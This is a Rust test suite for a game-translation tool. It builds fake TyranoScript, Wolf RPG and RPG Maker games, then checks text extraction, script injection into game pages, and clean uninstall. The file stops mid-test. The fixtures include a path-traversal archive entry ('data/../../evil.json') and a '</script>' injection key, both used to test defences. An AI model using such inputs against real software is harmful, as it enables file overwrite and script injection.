//! TyranoScript, Wolf RPG и старые RPG Maker на выдуманных играх.

use ob_core::detect::{detect, Engine};
use ob_core::{guard, asar::Asar, assets::Assets, dxa, extract, files, marshal, mask, rgss, tyrano, wolf, zip::Zip};
use serde_json::{json, Map, Value};
use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};

/// Папка выдуманной игры, после проверки удаляется сама.
struct Temp(tempfile::TempDir);
impl std::ops::Deref for Temp {
    type Target = Path;
    fn deref(&self) -> &Path {
        self.0.path()
    }
}
fn temp(name: &str) -> Temp {
    Temp(tempfile::Builder::new().prefix(name).tempdir().unwrap())
}

fn put(root: &Path, name: &str, data: impl AsRef<[u8]>) {
    let p = root.join(name);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, data).unwrap();
}

/// Вся папка игры до байта, кроме нашей.
fn snap(root: &Path) -> HashMap<PathBuf, Vec<u8>> {
    files::walk(root).into_iter().filter(|p| !p.to_string_lossy().contains("ob_translation")).map(|p| (p.clone(), fs::read(p).unwrap())).collect()
}

fn dict(v: Value) -> Map<String, Value> {
    v.as_object().unwrap().clone()
}

fn texts(g: &ob_core::detect::Game) -> Vec<(String, bool)> {
    extract(g, None).unwrap().into_iter().map(|f| (f.src, f.skip)).collect()
}

fn has(v: &[(String, bool)], s: &str) -> bool {
    v.iter().any(|x| x.0 == s && !x.1)
}

// ── TyranoScript ──

const KS: &str = "; comment\r\n*start|Beginning\r\n[title name=\"x\"]\n#anna:smile\nThe rain began[r]to fall.[l]\nSecond \\[line\\][p]\n#\n[glink text=\"Open the door\" target=\"*a\"]\n@button graphic=a.png text='Go home'\n[iscript]\nf.hint = 'A quiet voice calls'; f.k = 'key_one';\nif (f.a[0]) { x() }\n[endscript]\n[html]\n<b>Loud sign</b>\n[endhtml]\n/*\nhidden words\n*/\n[ptext text=&f.name]\n雨が[r]降る。[p]\n";

fn tyrano_files() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        ("index.html", b"<html><head><title>x</title></head><body></body></html>".to_vec()),
        ("tyrano/tyrano.js", b"1".to_vec()),
        ("data/system/Config.tjs", b";System.title = Rain Tale\r\n".to_vec()),
        ("data/scenario/first.ks", [b"\xef\xbb\xbf".as_slice(), KS.as_bytes()].concat()),
        ("data/scenario/cast.ks", b"[chara_new name=anna storage=a.png jname=\"Anna Reed\"]\n".to_vec()),
        ("data/bgimage/room.png", b"PNG".to_vec()),
    ]
}

fn check_tyrano(v: &[(String, bool)]) {
    for s in ["The rain began to fall.", "Second [line]", "Anna Reed", "Open the door", "Go home", "A quiet voice calls", "Loud sign", "雨が降る。"] {
        assert!(has(v, s), "{s}: {v:?}");
    }
    for s in ["comment", "hidden", "f.name", "Beginning", "smile"] {
        assert!(!v.iter().any(|x| x.0.contains(s)), "{s}");
    }
}

#[test]
fn tyrano_folder() {
    let d = temp("ty_folder");
    put(&d, "Tale.exe", "MZ");
    tyrano_files().iter().for_each(|(n, b)| put(&d, n, b));
    let g = detect(&d).unwrap();
    assert_eq!((g.engine, g.label.as_str(), g.name.as_str()), (Engine::Tyrano, "TyranoScript", "Rain Tale"));
    check_tyrano(&texts(&g));
    let was = snap(&d);
    tyrano::install(&g, &dict(json!({"a</script>": "б"})), Some("http://127.0.0.1:1/x"), "ru").unwrap();
    tyrano::install(&g, &dict(json!({})), None, "ru").unwrap();
    assert!(tyrano::installed(&g));
    let page = fs::read_to_string(d.join("index.html")).unwrap();
    assert_eq!(page.matches("ob_octopus.js").count(), 1);
    assert!(page.starts_with("<html><head><script src=\"ob_octopus.js\">"));
    assert!(!fs::read_to_string(d.join("ob_octopus.js")).unwrap().contains("__LINK__"));
    assert_eq!(tyrano::launch(&g), (d.join("Tale.exe"), vec![]));
    let a = Assets::open(&g);
    assert_eq!(a.list().iter().map(|i| i.path.as_str()).collect::<Vec<_>>(), ["data/bgimage/room.png"]);
    tyrano::uninstall(&g).unwrap();
    assert_eq!(was, snap(&d));
}

#[test]
fn tyrano_page_without_head() {
    for (page, start) in [("<!DOCTYPE html>\n<html lang=\"ja\">\n<body></body></html>", "<!DOCTYPE html>\n<html lang=\"ja\"><script "), ("<!doctype html><body></body>", "<!doctype html><script "), ("<header></header>", "<script ")] {
        let d = temp("ty_head");
        put(&d, "Tale.exe", "MZ");
        tyrano_files().iter().for_each(|(n, b)| put(&d, n, b));
        put(&d, "index.html", page);
        let g = detect(&d).unwrap();
        tyrano::install(&g, &dict(json!({})), None, "ru").unwrap();
        let t = fs::read_to_string(d.join("index.html")).unwrap();
        assert!(t.starts_with(start), "{t}");
        tyrano::uninstall(&g).unwrap();
        assert_eq!(fs::read_to_string(d.join("index.html")).unwrap(), page);
    }
}

fn asar(list: &[(String, Vec<u8>)]) -> Vec<u8> {
    let (mut tree, mut body) = (json!({"files": {}}), Vec::<u8>::new());
    for (n, b) in list {
        let mut at = &mut tree;
        let parts: Vec<&str> = n.split('/').collect();
        for p in &parts[..parts.len() - 1] {
            at = &mut at["files"][*p];
            if at.is_null() {
                *at = json!({"files": {}});
            }
        }
        at["files"][*parts.last().unwrap()] = json!({"size": b.len(), "offset": body.len().to_string()});
        body.extend(b);
    }
    let j = tree.to_string().into_bytes();
    let pad = (4 - j.len() % 4) % 4;
    let mut out = vec![];
    for n in [4, j.len() + pad + 8, j.len() + pad + 4, j.len()] {
        out.extend((n as u32).to_le_bytes());
    }
    out.extend(&j);
    out.extend(vec![0; pad]);
    out.extend(body);
    out
}

#[test]
fn tyrano_in_asar() {
    let d = temp("ty_asar");
    put(&d, "Tale.exe", "MZ");
    let mut list: Vec<(String, Vec<u8>)> = tyrano_files().into_iter().map(|(n, b)| (n.to_string(), b)).collect();
    list.push(("package.json".into(), br#"{"name":"tale","main":"src/main.js"}"#.to_vec()));
    put(&d, "resources/app.asar", asar(&list));
    let g = detect(&d).unwrap();
    assert_eq!(g.name, "Rain Tale");
    check_tyrano(&texts(&g));
    assert_eq!(Asar::open(&d.join("resources/app.asar")).unwrap().read("data/bgimage/room.png").unwrap(), b"PNG");
    let a = Assets::open(&g);
    let i = a.list().into_iter().find(|i| i.kind == "image").unwrap();
    assert_eq!(a.read(&i.path, i.pack.as_deref()).unwrap(), b"PNG");
    assert!(a.replace(&i.path, i.pack.as_deref(), vec![1]).is_err());
    let was = snap(&d);
    tyrano::install(&g, &dict(json!({"a": "б"})), None, "ru").unwrap();
    // Игру с нашей папкой узнаём так же, как и без неё
    assert_eq!(detect(&d).unwrap(), g);
    let app = d.join("resources/app");
    let pkg: Value = serde_json::from_str(&fs::read_to_string(app.join("package.json")).unwrap()).unwrap();
    assert_eq!((pkg["name"].as_str(), pkg["main"].as_str()), (Some("tale"), Some("ob_octopus_main.js")));
    let shim = fs::read_to_string(app.join("ob_octopus_main.js")).unwrap();
    assert!(shim.contains("\"src/main.js\"") && !shim.contains("__MAIN__") && !shim.contains("__LOAD__"), "{shim}");
    tyrano::uninstall(&g).unwrap();
    assert_eq!(was, snap(&d));
    assert!(!app.exists());
}

fn pairs(list: &[(String, Vec<u8>)]) -> Vec<(&str, Vec<u8>)> {
    list.iter().map(|(n, b)| (n.as_str(), b.clone())).collect()
}

fn maker_files() -> Vec<(String, Vec<u8>)> {
    [
        ("package.json", r#"{"name":"maker","main":"index.html"}"#),
        ("index.html", "<html><head></head><body></body></html>"),
        ("js/rmmz_core.js", "Utils.RPGMAKER_VERSION = \"1.8.0\";"),
        ("js/plugins.js", "var $plugins = [];"),
        ("data/System.json", r#"{"gameTitle":"Packed Tale","encryptionKey":"000102030405060708090a0b0c0d0e0f"}"#),
        ("data/Map001.json", r#"{"displayName":"Harbour","events":[]}"#),
        ("data/../../evil.json", "{}"),
    ]
    .into_iter()
    .map(|(n, b)| (n.to_string(), b.as_bytes().to_vec()))
    .chain([("img/pictures/a.png_".into(), [b"RPGMV\0\0\0\0\x03\x01\0\0\0\0\0".to_vec(), (0..16).map(|i| b"0123456789abcdef"[i] ^ i as u8).collect(), b"tail".to_vec()].concat())])
    .collect()
}

#[test]
fn maker_in_one_archive() {
    use ob_core::packed;
    for kind in ["resources/app.asar", "package.nw", "Game.exe"] {
        let d = temp(&format!("mz_{}", kind.replace(['/', '.'], "_")));
        put(&d, "Game.exe", "MZ");
        let list = maker_files();
        match kind {
            "Game.exe" => put(&d, kind, [b"MZ stub".to_vec(), zip(&pairs(&list))].concat()),
            "package.nw" => put(&d, kind, zip(&pairs(&list))),
            _ => put(&d, kind, asar(&list)),
        }
        let g = detect(&d).unwrap();
        assert_eq!((g.engine, g.name.as_str(), g.label.as_str()), (Engine::Rpgm, "Packed Tale", "RPG Maker MZ 1.8.0"), "{kind}");
        let v = texts(&g);
        assert!(has(&v, "Harbour"), "{kind}");
        assert_eq!(ob_core::gaps(&g), 0);
        assert!(!d.join("evil.json").exists() && !d.join("ob_translation/evil.json").exists());
        // Своя копия данных не делает игру другой, а картинки открываются прямо из архива
        assert_eq!(detect(&d).unwrap(), g);
        let a = Assets::open(&g);
        let i = a.list().into_iter().find(|i| i.kind == "image").unwrap();
        assert_eq!(a.read(&i.path, i.pack.as_deref()).unwrap(), b"0123456789abcdeftail");
        let was = snap(&d);
        let p = packed::find(&d, &g.start).unwrap();
        packed::install(&p, &g, &dict(json!({"Harbour": "Гавань"})), Some("http://x"), "ru").unwrap();
        assert!(packed::installed(&g) && detect(&d).unwrap() == g, "{kind}");
        let js = fs::read_to_string(d.join(if kind.ends_with("asar") { "resources/app/ob_octopus.js" } else { "ob_translation/ob_octopus.js" })).unwrap();
        assert!(js.contains("Гавань") && !js.contains("__DICT__") && !js.contains("__SWAP__"));
        let (exe, args) = tyrano::launch(&g);
        assert_eq!((exe.file_name().unwrap().to_str().unwrap(), args.len()), match kind { "Game.exe" => ("Game_ob.exe", 0), "package.nw" => ("Game.exe", 1), _ => ("Game.exe", 0) });
        packed::uninstall(&g).unwrap();
        assert_eq!(was, snap(&d), "{kind}");
        // Игру обновили: копия данных делается заново
        let mut list = maker_files();
        list[5].1 = br#"{"displayName":"New harbour","events":[]}"#.to_vec();
        match kind {
            "Game.exe" => put(&d, kind, [b"MZ stub".to_vec(), zip(&pairs(&list))].concat()),
            "package.nw" => put(&d, kind, zip(&pairs(&list))),
            _ => put(&d, kind, asar(&list)),
        }
        assert!(has(&texts(&g), "New harbour"));
    }
}

#[test]
fn ajin() {
    let d = temp("ajin");
    put(&d, "Game.exe", "MZ");
    let list: Vec<(String, Vec<u8>)> = tyrano_files().into_iter().map(|(n, b)| (n.to_string(), b)).collect();
    put(&d, "resources/app.asar", asar(&list));
    put(&d, "resources/app/package.json", r#"{"main":"main.js"}"#);
    put(&d, "resources/app/main.js", "start()");
    // Правка автора главнее того, что лежит в архиве
    put(&d, "resources/app/override/data/scenario/cast.ks", "[chara_new name=anna jname=\"Anna Black\"]\nFresh words[p]\n");
    let g = detect(&d).unwrap();
    assert_eq!(g.label, "AjinSyoujyo");
    let v = texts(&g);
    assert!(has(&v, "Fresh words") && has(&v, "Anna Black") && !has(&v, "Anna Reed") && has(&v, "Open the door"));
    let was = snap(&d);
    tyrano::install(&g, &dict(json!({"a": "б"})), None, "ru").unwrap();
    tyrano::install(&g, &dict(json!({"a": "б"})), None, "ru").unwrap();
    let main = fs::read_to_string(d.join("resources/app/main.js")).unwrap();
    assert!(main.starts_with("start()") && main.matches("ob_octopus_add.js").count() == 1);
    assert!(tyrano::installed(&g));
    tyrano::uninstall(&g).unwrap();
    assert_eq!(was, snap(&d));
}

fn zip(list: &[(&str, Vec<u8>)]) -> Vec<u8> {
    use std::io::Write;
    let (mut out, mut dir) = (vec![], vec![]);
    for (i, (n, b)) in list.iter().enumerate() {
        let mut z = flate2::write::DeflateEncoder::new(vec![], flate2::Compression::default());
        z.write_all(b).unwrap();
        let (m, d) = if i % 2 == 0 { (8u16, z.finish().unwrap()) } else { (0, b.clone()) };
        let at = out.len() as u32;
        let mut h = vec![20, 0, 0, 0];
        h.extend(m.to_le_bytes());
        h.extend([0; 4]);
        let mut c = flate2::Crc::new();
        c.update(b);
        h.extend(c.sum().to_le_bytes());
        h.extend((d.len() as u32).to_le_bytes());
        h.extend((b.len() as u32).to_le_bytes());
        h.extend((n.len() as u16).to_le_bytes());
        h.extend([0; 2]);
        out.extend(b"PK\x03\x04");
        out.extend(&h);
        out.extend(n.as_bytes());
        out.extend(d);
        dir.extend(b"PK\x01\x02\x14\0");
        dir.extend(&h);
        dir.extend([0; 10]);
        dir.extend(at.to_le_bytes());
        dir.extend(n.as_bytes());
    }
    let at = out.len() as u32;
    out.extend(&dir);
    out.extend(b"PK\x05\x06\0\0\0\0");
    out.extend((list.len() as u16).to_le_bytes());
    out.extend((list.len() as u16).to_le_bytes());
    out.extend((dir.len() as u32).to_le_bytes());
    out.extend(at.to_le_bytes());
    out.extend([0, 0]);
    out
}

#[test]
fn tyrano_in_zip() {
    let list = tyrano_files();
    // Игра приклеена к exe
    let d = temp("ty_zip");
    put(&d, "Tale.exe", [b"MZ-some-code".as_slice(), &zip(&list)].concat());
    let g = detect(&d).unwrap();
    check_tyrano(&texts(&g));
    let was = snap(&d);
    tyrano::install(&g, &dict(json!({"a": "б"})), None, "ru").unwrap();
    let (exe, args) = tyrano::launch(&g);
    assert_eq!((exe.file_name().unwrap().to_str(), args.len()), (Some("Tale_ob.exe"), 0));
    let z = Zip::open(&exe).unwrap();
    assert!(String::from_utf8(z.read("index.html").unwrap()).unwrap().starts_with("<html><head><script>try{"));
    assert_eq!(z.read("data/bgimage/room.png").unwrap(), b"PNG");
    assert_eq!(z.index.len(), list.len());
    assert!(d.join("ob_translation/ob_octopus.js").is_file());
    // Копия рядом не должна стать «другой игрой»
    assert_eq!(detect(&d).unwrap().start, g.start);
    tyrano::uninstall(&g).unwrap();
    assert_eq!(was, snap(&d));
    // Игра лежит отдельным архивом
    let d = temp("ty_nw");
    put(&d, "nw.exe", "MZ");
    put(&d, "package.nw", zip(&list));
    let g = detect(&d).unwrap();
    tyrano::install(&g, &dict(json!({"a": "б"})), None, "ru").unwrap();
    assert_eq!(tyrano::launch(&g), (d.join("nw.exe"), vec![d.join("ob_translation/package.nw")]));
}

// ── Wolf RPG ──

fn u(n: usize) -> [u8; 4] {
    (n as u32).to_le_bytes()
}

fn ws(s: &str, utf8: bool) -> Vec<u8> {
    let mut b = if utf8 { s.as_bytes().to_vec() } else { encoding_rs::SHIFT_JIS.encode(s).0.into_owned() };
    b.push(0);
    [u(b.len()).to_vec(), b].concat()
}

fn cmd(code: usize, args: &[usize], strs: &[&str], utf8: bool, tail: bool) -> Vec<u8> {
    let mut o = vec![args.len() as u8 + 1];
    o.extend(u(code));
    args.iter().for_each(|a| o.extend(u(*a)));
    o.extend([0, strs.len() as u8]);
    strs.iter().for_each(|s| o.extend(ws(s, utf8)));
    if code == 201 {
        o.extend([1, 0, 0, 0, 0, 0, 0]);
        o.extend(u(2));
        o.extend([1, 0, 1, 0, 0x1d, 1, 9, 0, 0, 0, 1, 0]);
    } else {
        o.push(0);
    }
    if tail {
        o.extend([2, 7, 7]);
    }
    o
}

fn page(cmds: &[Vec<u8>], utf8: bool) -> Vec<u8> {
    let mut o = vec![0x79];
    o.extend(u(0));
    o.extend(ws("Chara/hero.png", utf8));
    o.extend([0; 4 + 37 + 6]);
    o.extend(u(1));
    o.extend([1, 0, 1, 0]);
    o.extend(u(cmds.len()));
    cmds.iter().for_each(|c| o.extend(c));
    o.extend(u(3));
    o.extend([0, 0, 0, 0x7a]);
    o
}

fn wmap(cmds: &[Vec<u8>], utf8: bool, version: usize) -> Vec<u8> {
    let mut b = ws("map", utf8);
    b.extend(u(0));
    b.extend(u(2));
    b.extend(u(1));
    b.extend(u(1));
    if version >= 0x67 {
        b.extend(u(0));
        b.extend(u(3));
    }
    b.extend([5; 2 * 3 * 4]);
    b.extend([0x6f, 0x39, 0x30, 0, 0]);
    b.extend(u(0));
    b.extend(ws("event", utf8));
    b.extend(u(1));
    b.extend(u(1));
    b.extend(u(1));
    b.extend(u(0));
    b.extend(page(cmds, utf8));
    b.extend([0x70, 0x66]);
    let mut o = b"\0\0\0\0\0\0\0\0\0\0WOLFM\0".to_vec();
    o.push(if utf8 { 0x55 } else { 0 });
    o.extend([0; 3]);
    o.extend(u(version));
    o.push(0);
    if version >= 0x65 {
        // Плитки одинаковые: сжаты повтором, остальное лежит как есть
        let p = b.windows(24).position(|w| w == [5; 24]).unwrap() + 1;
        let mut z = vec![];
        for (part, low) in [(&b[..p], 15u8), (&b[p + 23..], 0)] {
            let mut n = part.len() - 15;
            z.push(0xf0 | low);
            while n >= 255 {
                z.push(255);
                n -= 255;
            }
            z.push(n as u8);
            z.extend(part);
            if low > 0 {
                z.extend([1, 0, 23 - 4 - 15]);
            }
        }
        o.extend(u(b.len()));
        o.extend(u(z.len()));
        o.extend(z);
    } else {
        o.extend(b);
    }
    o
}

fn game_dat() -> Vec<u8> {
    let mut o = b"\0W\0\0OL\0FM\0".to_vec();
    o.extend(u(2));
    o.extend([1, 2]);
    o.extend(u(8));
    o.extend(ws("静かな町", false));
    o.extend(ws("0000-0000", false));
    o.extend(u(3));
    o.extend([9, 9, 9]);
    ["MS Gothic", "", "", "", "Chara/a.png"].iter().for_each(|s| o.extend(ws(s, false)));
    let size = o.len();
    o.extend(u(0));
    o.extend(u(1));
    o.extend(u(1));
    o.extend([0, 0]);
    let at = o.len();
    o.extend(u(at));
    o.extend(u(at + 4));
    o.extend([1, 2, 3]);
    let n = o.len() - 1;
    o[size..size + 4].copy_from_slice(&u(n));
    o
}

fn database() -> Vec<u8> {
    let mut o = b"\0W\0\0OL\0FM\0".to_vec();
    o.push(0xc1);
    o.extend(u(1));
    o.extend([0xfe, 0xff, 0xff, 0xff]);
    o.extend(u(0));
    o.extend(u(3));
    o.extend(u(1000));
    o.extend(u(2000));
    o.extend(u(2001));
    o.extend(u(2));
    for (a, b) in [("薬草", "体力を回復する。"), ("bgm_field", "Picture/a.png")] {
        o.extend(u(7));
        o.extend(ws(a, false));
        o.extend(ws(b, false));
    }
    o.push(0xc1);
    o
}

fn common(cmds: &[Vec<u8>]) -> Vec<u8> {
    let mut o = b"\0W\0\0OL\0FC\0".to_vec();
    o.push(0x90);
    o.extend(u(1));
    o.push(0x8e);
    o.extend([0; 15]);
    o.extend(ws("処理", false));
    o.extend(u(cmds.len()));
    cmds.iter().for_each(|c| o.extend(c));
    o.extend(ws("", false));
    o.extend(ws("メモ", false));
    o.push(0x8f);
    o.extend(u(1));
    o.extend(ws("引数", false));
    o.extend(u(1));
    o.push(0);
    o.extend(u(1));
    o.extend(u(1));
    o.extend(ws("選択", false));
    o.extend(u(1));
    o.extend(u(1));
    o.extend(u(5));
    o.extend([0; 0x1d]);
    (0..100).for_each(|_| o.extend(ws("", false)));
    o.push(0x91);
    o.extend(ws("", false));
    o.push(0x92);
    o.extend(ws("", false));
    o.extend(u(0));
    o.extend([0x92, 0x8f]);
    o
}

const SAY: &str = "@1\r\n今日はとても静かな夜だ。\r\nどこかで\\c[2]鐘\\c[0]が鳴る。";

fn wolf_files() -> Vec<(&'static str, Vec<u8>)> {
    let c = |code, args: &[usize], s: &[&str]| cmd(code, args, s, false, false);
    vec![
        ("BasicData/Game.dat", game_dat()),
        ("BasicData/DataBase.dat", database()),
        ("BasicData/CommonEvent.dat", common(&[c(122, &[3000000, 0], &["赤い扉"]), c(112, &[1], &["赤い扉"]), c(300, &[1], &["表示処理", "扉が開いた"]), c(103, &[], &["覚え書き"])])),
        ("MapData/Map001.mps", wmap(&[c(101, &[], &[SAY]), c(201, &[1], &[]), c(102, &[1], &["はい", "いいえ"]), c(150, &[0x20, 1], &["看板"]), c(150, &[0, 1], &["絵/家"])], false, 0x64)),
        ("Picture/a.png", b"PNG".to_vec()),
    ]
}

fn check_wolf(v: &[(String, bool)]) {
    for s in ["静かな町", "薬草", "体力を回復する。", "扉が開いた", "はい", "いいえ", "看板", &SAY.replace('\r', "")] {
        assert!(has(v, s), "{s}: {v:?}");
    }
    // Игра сравнивает эту строку: сама программа её не переводит
    assert!(v.iter().any(|x| x.0 == "赤い扉" && x.1));
    for s in ["覚え書き", "処理", "絵/家", "表示処理"] {
        assert!(!v.iter().any(|x| x.0 == s), "{s}");
    }
    assert!(!has(v, "bgm_field"));
}

#[test]
fn wolf_mouse() {
    let d = temp("wolf_mouse");
    put(&d, "Game.exe", "MZ");
    wolf_files().iter().for_each(|(n, b)| put(&d, &format!("Data/{n}"), b));
    let g = detect(&d).unwrap();
    let none = Map::new();
    // Событие запускается только по вызову: врать, что мышь включена, нельзя
    let was = snap(&d);
    assert!(wolf::install(&g, &none, true).is_err());
    assert_eq!(was, snap(&d));
    let p = d.join("Data/BasicData/CommonEvent.dat");
    let mut old = fs::read(&p).unwrap();
    old[20] = 0x23;
    fs::write(&p, &old).unwrap();
    let was = snap(&d);
    wolf::install(&g, &none, true).unwrap();
    let new = fs::read(&p).unwrap();
    let on = |v: usize| [vec![5], u(121).to_vec(), u(v).to_vec(), u(1).to_vec(), u(0).to_vec(), u(0).to_vec(), vec![0, 0, 0]].concat();
    // 11 байт заголовка, метка и 15 байт события, потом имя и число команд
    let at = 11 + 4 + 1 + 15 - 1 + ws("処理", false).len();
    let at = (at - 2..at + 3).find(|i| old[*i..*i + 4] == u(4) && old[*i + 4..].len() + 48 == new[*i + 4..].len()).unwrap();
    assert_eq!(new[at..at + 4], u(6));
    assert_eq!(new[at + 4..at + 52], [on(9000073), on(9000074)].concat());
    assert_eq!(new[at + 52..], old[at + 4..]);
    // Вместе с переводом и без него
    wolf::install(&g, &dict(json!({"扉が開いた": "Дверь открыта"})), true).unwrap();
    assert!(fs::read(&p).unwrap()[at + 4..].starts_with(&on(9000073)));
    check_wolf(&texts(&g));
    wolf::install(&g, &none, false).unwrap();
    assert_eq!(fs::read(&p).unwrap(), old);
    wolf::uninstall(&d).unwrap();
    assert_eq!(was, snap(&d));
}

/// Проверка на своей копии игры: `OB_WOLF=<папка> cargo test wolf_real -- --ignored --nocapture`.
/// Вместо перевода ставит одинаковые русские буквы и печатает только числа.
/// С `OB_KEEP=1` перевод остаётся в копии.
#[test]
#[ignore]
fn wolf_real() {
    let d = std::path::PathBuf::from(std::env::var("OB_WOLF").unwrap());
    let g = detect(&d).unwrap();
    let was = snap(&d);
    let all = texts(&g);
    let tr: Map<String, Value> = all.iter().filter(|x| !x.1).filter_map(|x| {
        let m = mask::mask("wolf", &x.0);
        let mut tag = false;
        let ru: String = m.text.chars().map(|c| {
            tag = c == '<' || tag && c != '>';
            if !tag && c.is_alphabetic() { 'ш' } else { c }
        }).collect();
        Some((x.0.clone(), mask::unmask(&m, &ru)?.into()))
    }).collect();
    wolf::install(&g, &tr, false).unwrap();
    let new = snap(&d);
    println!("строк {}, служебных {}, с заменой {}, изменено файлов {}", all.len(), all.iter().filter(|x| x.1).count(), tr.len(), was.iter().filter(|(p, b)| new.get(*p) != Some(b)).count());
    if std::env::var_os("OB_KEEP").is_none() {
        wolf::uninstall(&d).unwrap();
        assert_eq!(was, snap(&d));
    }
}

#[test]
fn wolf_loose() {
    let d = temp("wolf");
    put(&d, "Game.exe", "MZ");
    wolf_files().iter().for_each(|(n, b)| put(&d, &format!("Data/{n}"), b));
    let g = detect(&d).unwrap();
    assert_eq!((g.engine, g.name.as_str()), (Engine::Wolf, "静かな町"));
    check_wolf(&texts(&g));
    let was = snap(&d);
    let long = "@1\nСегодня очень тихая ночь, и где-то далеко, за рекой и старым лесом, без остановки звонит большой \\c[2]колокол\\c[0], а люди в городе давно привыкли к нему и крепко спят до утра.";
    let tr = dict(json!({ SAY.replace('\r', ""): long, "静かな町": "Тихий город", "薬草": "Трава", "はい": "Да, їжак", "看板": "Вывеска" }));
    wolf::install(&g, &tr, false).unwrap();
    assert!(wolf::installed(&d));
    // Свой же файл разбирается заново, а исходный текст по-прежнему берётся из копии
    check_wolf(&texts(&g));
    let again = temp("wolf_again");
    put(&again, "Game.exe", "MZ");
    for (n, _) in wolf_files() {
        put(&again, &format!("Data/{n}"), fs::read(d.join("Data").join(n)).unwrap());
    }
    let g2 = detect(&again).unwrap();
    assert_eq!(g2.name, "Тихий город");
    let v = texts(&g2);
    assert!(has(&v, "Трава") && has(&v, "Да, iжак") && has(&v, "Вывеска") && has(&v, "いいえ"));
    // Длинная реплика стала несколькими окнами, в каждом портрет
    let boxes: Vec<_> = v.iter().filter(|x| x.0.starts_with("@1\n")).collect();
    assert!(boxes.len() > 1, "{v:?}");
    assert_eq!(boxes.iter().map(|b| b.0[3..].replace('\n', " ")).collect::<Vec<_>>().join(" "), long[3..]);
    let gd = fs::read(d.join("Data/BasicData/Game.dat")).unwrap();
    let at = gd.len() - 11;
    assert_eq!(gd[at..at + 4], u(at));
    wolf::install(&g, &dict(json!({})), false).unwrap();
    assert_eq!(fs::read(d.join("Data/BasicData/Game.dat")).unwrap(), game_dat());
    wolf::uninstall(&d).unwrap();
    assert_eq!(was, snap(&d));
}

/// Игра сама читает текст построчно: `END` отделяет страницы, и по ней же цикл выходит.
#[test]
fn wolf_marks_between_pages_stay() {
    let d = temp("wolf_marks");
    put(&d, "Game.exe", "MZ");
    let page = "The rain keeps falling on the old roof\r\nand nobody in the house can sleep now.\r\nEND\r\nMorning came.\nEND\n";
    let c = |code, args: &[usize], s: &[&str]| cmd(code, args, s, false, false);
    put(&d, "Data/BasicData/Game.dat", game_dat());
    put(&d, "Data/BasicData/CommonEvent.dat", common(&[c(122, &[1600005, 0], &[page]), c(122, &[1600006, 256], &["\nEND"]), c(112, &[1], &["END", "", "", ""])]));
    let g = detect(&d).unwrap();
    let v = texts(&g);
    let first = "The rain keeps falling on the old roof\nand nobody in the house can sleep now.";
    assert!(has(&v, first) && has(&v, "Morning came."), "{v:?}");
    assert!(!v.iter().any(|x| x.0.contains("END")), "{v:?}");
    // Перевод метки мог остаться от прошлой версии программы
    let tr = dict(json!({ first: "Дождь всё идёт и идёт по старой крыше, и никто в доме уже не может уснуть", "Morning came.": "Настало утро.", "END": "КОНЕЦ", "\nEND": "КОНЕЦ" }));
    wolf::install(&g, &tr, false).unwrap();
    let b = fs::read(d.join("Data/BasicData/CommonEvent.dat")).unwrap();
    let t = encoding_rs::SHIFT_JIS.decode(&b).0.into_owned();
    assert!(!t.contains("КОН") && t.contains("Настало утро.\nEND\n") && t.contains("\r\nEND\r\nНастало"));
    assert_eq!(t.matches("END").count(), 4);
    // Страница не стала длиннее, чем была
    assert_eq!(t[t.find("Дождь").unwrap()..].split("\r\nEND").next().unwrap().lines().count(), 2);
}

/// Сцены в таблицах: игра загружает их в базу данных во время игры.
#[test]
fn wolf_scenes_in_csv() {
    let d = temp("wolf_csv");
    put(&d, "Game.exe", "MZ");
    let c = |code, args: &[usize], s: &[&str]| cmd(code, args, s, false, false);
    put(&d, "Data/BasicData/Game.dat", game_dat());
    put(&d, "Data/BasicData/CommonEvent.dat", common(&[
        c(251, &[20, 0, 0, 0, 10000], &["Data/Scene/\\s[1].csv", "", "", ""]),
        c(251, &[20, 0, 0, 0x1000, 10], &["Data/Out/list.csv", "", "", ""]),
    ]));
    let rows = "文章,番号,絵,\r\n,0,room_a.png,\r\n\"Anna: \"\"Wait, please!\"\"\nShe ran after him.\",1,,\r\n雨が降る。,2,,\r\nIt was late.,3,,\r\n";
    let raw = encoding_rs::SHIFT_JIS.encode(rows).0.into_owned();
    put(&d, "Data/Scene/10.csv", &raw);
    put(&d, "Data/Out/list.csv", "Name,1\r\nMade by the game,2\r\n");
    let g = detect(&d).unwrap();
    let v = texts(&g);
    assert!(has(&v, "雨が降る。") && has(&v, "It was late.") && has(&v, "Anna: \"Wait, please!\"\nShe ran after him."), "{v:?}");
    for s in ["文章", "番号", "room_a.png", "Made by the game"] {
        assert!(!has(&v, s), "{s}");
    }
    let was = snap(&d);
    wolf::install(&g, &dict(json!({"雨が降る。": "Дождь, \"да\"", "It was late.": "Было поздно."})), false).unwrap();
    let t = encoding_rs::SHIFT_JIS.decode(&fs::read(d.join("Data/Scene/10.csv")).unwrap()).0.into_owned();
    assert_eq!(t, rows.replace("雨が降る。", "\"Дождь, \"\"да\"\"\"").replace("It was late.", "Было поздно."));
    wolf::uninstall(&d).unwrap();
    assert_eq!(was, snap(&d));
}

/// В японских шрифтах русская буква шириной с иероглиф.
#[test]
fn wolf_font_for_cyrillic() {
    let d = temp("wolf_font");
    put(&d, "Game.exe", "MZ");
    wolf_files().iter().for_each(|(n, b)| put(&d, &format!("Data/{n}"), b));
    let g = detect(&d).unwrap();
    let p = d.join("Data/BasicData/Game.dat");
    let font = |s: &str| fs::read(&p).unwrap().windows(s.len()).any(|w| w == s.as_bytes());
    // Латинице шрифт автора подходит
    wolf::install(&g, &dict(json!({"薬草": "Herb"})), false).unwrap();
    assert!(font("MS Gothic") && !font("Yu Gothic UI"));
    wolf::install(&g, &dict(json!({"薬草": "Трава"})), false).unwrap();
    assert!(!font("MS Gothic") && font("Yu Gothic UI"));
    let b = fs::read(&p).unwrap();
    assert_eq!(b[b.len() - 11..b.len() - 7], u(b.len() - 11));
    wolf::uninstall(&d).unwrap();
    assert_eq!(fs::read(&p).unwrap(), game_dat());
}

#[test]
fn wolf_new_format() {
    let d = temp("wolf35");
    put(&d, "Game.exe", "MZ");
    put(&d, "Data/BasicData/Game.dat", game_dat());
    put(&d, "Data/MapData/M.mps", wmap(&[cmd(101, &[], &["Привет, 町"], true, true)], true, 0x67));
    let g = detect(&d).unwrap();
    assert!(has(&texts(&g), "Привет, 町"));
    wolf::install(&g, &dict(json!({"Привет, 町": "Привіт"})), false).unwrap();
    fs::remove_file(d.join("Data/MapData/M.mps.ob_backup")).unwrap();
    assert!(has(&texts(&g), "Привіт"));
